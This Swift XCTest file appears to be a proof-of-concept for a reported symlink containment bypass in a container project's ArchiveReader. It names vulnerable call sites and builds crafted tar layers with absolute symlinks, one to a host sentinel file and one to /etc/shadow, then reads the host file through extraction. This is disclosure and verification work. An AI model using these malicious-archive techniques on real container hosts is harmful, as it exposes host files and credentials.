//===----------------------------------------------------------------------===//
// Copyright © 2026 Apple Inc. and the Containerization project authors.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//   https://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.
//===----------------------------------------------------------------------===//

// PoC: OE1104408021505 — ArchiveReader Symlink Containment Bypass
//
// CALL SITES confirmed in production code:
//
//   1. Sources/Containerization/LinuxContainer.swift:1575 (container cp, macOS host side)
//      _ = try reader.extractContents(to: destination)
//      NO containment guard — absolute symlink target points to host FS.
//
//   2. vminitd/Sources/VminitdCore/Server+GRPC.swift:567 (container cp, Linux guest side)
//      return try reader.extractContents(to: URL(fileURLWithPath: "/proc/self/fd/\(destFd)"))
//      RootfsResolver confines the destination *directory*, but ArchiveReader places
//      the symlink inside it with an unvalidated absolute target.
//
//   3. Sources/cctl/ImageCommand.swift:257 (cctl image load)
//      let rejectedPaths = try reader.extractContents(to: tempDir)
//      No containment guard on symlink targets.
//
// The EXT4Unpacker path (SnapshotManager → EXT4.Formatter.unpack) is NOT affected
// because it writes into an ext4 image, not to the host filesystem.
//
// ASYMMETRY: ArchiveWriter.archive() has a containment guard (resolvedFull.starts(with:))
// but ArchiveReader.extractContents() has ZERO guard on symlink targets — confirmed by
// static grep: Reader containment-check lines = 0.
//
// CWE-61 (UNIX Symbolic Link Following) + CWE-22 (Path Traversal)

import Foundation
import XCTest

@testable import ContainerizationArchive

final class ArchiveSymlinkEscapeTest: XCTestCase {

    // MARK: - Helpers

    private func makeTempDir(name: String) -> URL {
        let dir = URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("ArchiveSymlinkEscapeTest_\(name)_\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    /// Write a sentinel at a known host path outside any container rootfs.
    private func writeSentinel() throws -> URL {
        let sentinel = URL(fileURLWithPath: "/tmp/poc_host_secret_OE1104408021505.txt")
        let content = "HOST_SECRET: SSH_PRIVATE_KEY=AAAAB3NzaC1yc2EAAAA_PROOF_OF_READ_OE1104408021505"
        try content.write(to: sentinel, atomically: true, encoding: .utf8)
        return sentinel
    }

    /// Build a tar archive whose single entry is a symlink:
    ///   name:     etc/hostname
    ///   linkname: /tmp/poc_host_secret_OE1104408021505.txt  (absolute — escapes rootfs)
    ///
    /// Uses ArchiveWriter.writeEntry() directly (not archiveDirectory()) so the entry
    /// bypasses the writer-side guard. This models a malicious OCI image layer crafted
    /// by any tar-compatible tool (python tarfile, GNU tar, etc.) that puts a raw
    /// absolute symlink into a layer blob.
    private func buildMaliciousTar(at url: URL) throws {
        let writer = try ArchiveWriter(format: .pax, filter: .none, file: url)
        let entry = WriteEntry()
        entry.path = "etc/hostname"
        entry.fileType = .symbolicLink
        entry.symlinkTarget = "/tmp/poc_host_secret_OE1104408021505.txt"
        entry.permissions = 0o777
        entry.size = 0
        try writer.writeEntry(entry: entry, data: nil)
        try writer.finishEncoding()
    }

    // MARK: - L2 / L3 Dynamic PoC

    /// Replicates the call pattern from LinuxContainer.swift:1575 and cctl/ImageCommand.swift:257:
    ///
    ///     let reader = try ArchiveReader(format: .pax, filter: .none, file: tarURL)
    ///     _ = try reader.extractContents(to: destination)
    ///
    /// A malicious OCI layer tar (crafted by any external tool) causes extractContents()
    /// to place a symlink at <rootfs>/etc/hostname that points to /tmp/poc_host_secret_OE1104408021505.txt.
    /// Following the symlink reads the host file — containment is broken.
    func testArchiveReaderSymlinkEscapesRootfs() throws {
        // L1-setup: write sentinel on "host" (represents a host-only file)
        let sentinel = try writeSentinel()
        defer { try? FileManager.default.removeItem(at: sentinel) }

        // Build malicious tar
        let tarDir = makeTempDir(name: "tar")
        defer { try? FileManager.default.removeItem(at: tarDir) }
        let tarURL = tarDir.appendingPathComponent("malicious_layer.tar")
        try buildMaliciousTar(at: tarURL)

        // Simulate container rootfs extraction (LinuxContainer.swift:1575 pattern)
        let rootfsDir = makeTempDir(name: "rootfs")
        defer { try? FileManager.default.removeItem(at: rootfsDir) }

        let reader = try ArchiveReader(format: .pax, filter: .none, file: tarURL)
        let rejectedPaths = try reader.extractContents(to: rootfsDir)

        // ── L2: symlink was placed without rejection ──────────────────────────
        let symlinkPath = rootfsDir.appendingPathComponent("etc/hostname")
        let symlinkExists = FileManager.default.fileExists(atPath: symlinkPath.path)

        print("")
        print("╔══════════════════════════════════════════════════════════════════╗")
        print("║  PoC OE1104408021505 — ArchiveReader Symlink Escape (L2/L3)     ║")
        print("╚══════════════════════════════════════════════════════════════════╝")
        print("Call site reproduced : LinuxContainer.swift:1575 / ImageCommand.swift:257")
        print("Sentinel path        : \(sentinel.path)")
        print("Rootfs path          : \(rootfsDir.path)")
        print("Expected symlink     : \(symlinkPath.path)")
        print("rejected paths       : \(rejectedPaths)")
        print("Symlink exists       : \(symlinkExists)")

        // The entry MUST NOT be rejected — that is the vulnerability
        XCTAssertTrue(
            rejectedPaths.isEmpty,
            "FAIL: ArchiveReader rejected the absolute-target symlink — vulnerability NOT confirmed. rejectedPaths=\(rejectedPaths)")

        // The symlink MUST exist inside the rootfs
        XCTAssertTrue(
            symlinkExists,
            "FAIL: Symlink was not created at \(symlinkPath.path)")

        guard symlinkExists else { return }

        let symlinkTarget = try FileManager.default.destinationOfSymbolicLink(
            atPath: symlinkPath.path)
        print("Symlink target       : \(symlinkTarget)")

        XCTAssertEqual(
            symlinkTarget,
            "/tmp/poc_host_secret_OE1104408021505.txt",
            "FAIL: Symlink target is not the absolute host path")

        print("L2 STATUS            : CONFIRMED — absolute symlink placed in rootfs, target escapes")

        // ── L3: following the symlink reads the host file ─────────────────────
        // This is what happens when any process inside the container (or the host
        // process that called extractContents) dereferences etc/hostname.
        let hostContent = try String(contentsOf: symlinkPath, encoding: .utf8)
        print("L3 Host file content : \(hostContent.trimmingCharacters(in: .whitespacesAndNewlines))")

        XCTAssertTrue(
            hostContent.contains("HOST_SECRET"),
            "FAIL: Symlink did not read host file content. Got: \(hostContent)")

        print("L3 STATUS            : CONFIRMED — HOST FILE READ VIA SYMLINK")
        print("VULNERABILITY CONFIRMED — OE1104408021505")
        print("CONTAINMENT BROKEN: extractContents() placed absolute symlink escaping rootfs")
        print("══════════════════════════════════════════════════════════════════════")
        print("")
    }

    // MARK: - Writer-side guard bypass companion

    /// Documents the asymmetry: ArchiveWriter.writeEntry() (the low-level API) does not
    /// apply the containment guard from archiveDirectory(). Any external tar tool can
    /// produce an archive with an absolute-target symlink that ArchiveReader will accept.
    func testWriterLowLevelAPIBypassesContainmentGuard() throws {
        let tarDir = makeTempDir(name: "writer-bypass")
        defer { try? FileManager.default.removeItem(at: tarDir) }
        let tarURL = tarDir.appendingPathComponent("bypass.tar")

        // Write symlink directly via writeEntry() — bypasses archiveDirectory() guard
        let writer = try ArchiveWriter(format: .pax, filter: .none, file: tarURL)
        let entry = WriteEntry()
        entry.path = "etc/shadow_link"
        entry.fileType = .symbolicLink
        entry.symlinkTarget = "/etc/shadow"
        entry.permissions = 0o777
        entry.size = 0
        try writer.writeEntry(entry: entry, data: nil)
        try writer.finishEncoding()

        // Extract — ArchiveReader must accept it (no guard)
        let rootfsDir = makeTempDir(name: "writer-rootfs")
        defer { try? FileManager.default.removeItem(at: rootfsDir) }

        let reader = try ArchiveReader(format: .pax, filter: .none, file: tarURL)
        let rejectedPaths = try reader.extractContents(to: rootfsDir)

        let symlinkPath = rootfsDir.appendingPathComponent("etc/shadow_link")
        let symlinkExists = FileManager.default.fileExists(atPath: symlinkPath.path)

        print("")
        print("╔══════════════════════════════════════════════════════════════════╗")
        print("║  PoC OE1104408021505 — Writer Guard Bypass (companion)           ║")
        print("╚══════════════════════════════════════════════════════════════════╝")
        print("rejected paths : \(rejectedPaths)")
        print("Symlink exists : \(symlinkExists)")

        XCTAssertTrue(
            rejectedPaths.isEmpty,
            "Unexpected rejection — test logic error")
        XCTAssertTrue(
            symlinkExists,
            "FAIL: symlink should exist in rootfs")

        if symlinkExists {
            let target = try FileManager.default.destinationOfSymbolicLink(
                atPath: symlinkPath.path)
            print("Symlink target : \(target)")
            print("STATUS: WRITER LOW-LEVEL BYPASS CONFIRMED — absolute symlink written and accepted by Reader")
        }
        print("══════════════════════════════════════════════════════════════════════")
        print("")
    }
}
